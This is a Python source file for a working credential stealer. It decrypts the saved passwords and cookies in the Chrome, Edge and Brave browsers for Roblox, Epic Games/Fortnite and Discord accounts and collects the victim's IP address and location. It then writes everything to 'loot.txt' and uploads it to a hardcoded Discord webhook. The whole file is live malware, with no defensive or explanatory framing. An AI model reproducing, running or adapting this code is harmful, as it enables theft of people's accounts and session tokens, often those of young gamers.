# src/main.py
import os, json, sqlite3, shutil, tempfile, base64, requests, win32crypt, subprocess
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
from ip_lookup import get_ip_info    # pulls GeoIP from ip-api.com

WEBHOOK = "https://discord.com/api/webhooks/1311353845737062441/q7kwntFFznYvhwjnM2-lps_qbT302AayNhgWNFyD0b-s2M3stn7E3gkxts4SMeYpEpUD"
ROLE_ID = "1585007206225543271"
BROWSERS = {
    "Chrome":  os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    "Edge":    os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    "Brave":   os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
}
TARGET_HOSTS = ("roblox.com", "fortnite.com", "discord.com", "discordapp.com", "epicgames.com", "account.epicgames.com")

def get_master_key(user_data_dir):
    ls = os.path.join(user_data_dir, "Local State")
    if not os.path.exists(ls): return None
    key = json.load(open(ls, "r", encoding="utf-8"))["os_crypt"]["encrypted_key"]
    key = base64.b64decode(key)[5:]
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_v10(value, master_key):
    try:
        iv  = value[3:15]; tag = value[-16:]; ct = value[15:-16]
        c   = AES.new(master_key, AES.MODE_GCM, iv)
        return unpad(c.decrypt(ct), 16).decode("utf-8", "ignore")
    except Exception:
        try:
            return win32crypt.CryptUnprotectData(value, None, None, None, 0)[1].decode("utf-8", "ignore")
        except Exception:
            return None

def read_db(path, master_key, table, want_hosts=None):
    tmp = tempfile.mktemp(suffix=".db")
    shutil.copy2(path, tmp)
    con = sqlite3.connect(tmp); out = []
    try:
        rows = con.execute(f"SELECT * FROM {table}").fetchall()
        cols = [c[0].lower() for c in con.execute(f"SELECT * FROM {table}").description]
        for r in rows:
            row = dict(zip(cols, r))
            host = row.get("host_key", row.get("origin_url", ""))
            if want_hosts and not any(h in host for h in want_hosts): continue
            blob = row.get("password_value", row.get("encrypted_value", b""))
            pw = decrypt_v10(blob, master_key) if blob else ""
            out.append(f"{host} | {row.get('username_value','')} | {pw}")
    except Exception as e: out.append(f"ERR {path}: {e}")
    con.close(); os.remove(tmp)
    return out

def grab_and_format():
    report = []
    # 1. IP & Geo
    ip_info = get_ip_info()
    report.append(f"IP: {ip_info['query']}")
    report.append(f"Location: {ip_info.get('city', 'N/A')}, {ip_info.get('country', 'N/A')}")
    report.append(f"ISP: {ip_info.get('isp', 'N/A')}")
    report.append("-" * 30)

    # 2. Parse Credentials
    creds = {"roblox.com": {}, "discord.com": {}, "fortnite.com": {}, "epicgames.com": {}}
    cookies = {"roblox.com": [], "discord.com": [], "fortnite.com": [], "epicgames.com": []}

    for name, d in BROWSERS.items():
        if not os.path.exists(d): continue
        mk = get_master_key(d)
        if not mk: continue
        for prof in os.listdir(d):
            pdir = os.path.join(d, prof)
            if not os.path.isdir(pdir): continue
            
            # LOGINS
            login = os.path.join(pdir, "Login Data")
            if os.path.exists(login):
                lines = read_db(login, mk, "logins", TARGET_HOSTS)
                for l in lines:
                    parts = l.split(" | ")
                    if len(parts) < 3: continue
                    host, user, pw = parts[0], parts[1], parts[2]
                    for k in creds.keys():
                        if k in host and pw:
                            creds[k][user] = pw

            # COOKIES (v10/v11)
            cookie = os.path.join(pdir, "Network", "Cookies") or os.path.join(pdir, "Cookies")
            if os.path.exists(cookie):
                tmp = tempfile.mktemp(suffix=".db"); shutil.copy2(cookie, tmp)
                con = sqlite3.connect(tmp)
                for host, val in con.execute("SELECT host_key, value FROM cookies"):
                    if any(h in host for h in TARGET_HOSTS):
                        for k in cookies.keys():
                            if k in host: cookies[k].append(f"{host}: {val}")
                con.close(); os.remove(tmp)

    # 3. Format Output
    report.append("account names :")
    report.append(f"<rblx:{next(iter(creds['roblox.com'].keys()), 'N/A')}> <fn:{next(iter(creds['epicgames.com'].keys()), 'N/A')}> <discord:{next(iter(creds['discord.com'].keys()), 'N/A')}>")
    report.append(f"Passwords:")
    for k,v in creds.items():
        if v: report.append(f"<{k.replace('.com','')}: {v}>")
    report.append("Cookies:")
    for k,v in cookies.items():
        if v: report.append(f"{k}:\n" + "\n".join(v[:3]))  # limit to first 3 for sanity

    return "\n".join(report)

if __name__ == "__main__":
    data = grab_and_format()
    with open("loot.txt", "w", encoding="utf-8") as f: f.write(data)
    with open("loot.txt", "rb") as f:
        requests.post(
            WEBHOOK,
            data={
                "content": f"<@&{ROLE_ID}> **Loot incoming**",
                "allowed_mentions": json.dumps({"roles": [ROLE_ID]}),
            },
            files={"file": ("loot.txt", f, "text/plain")},
        )
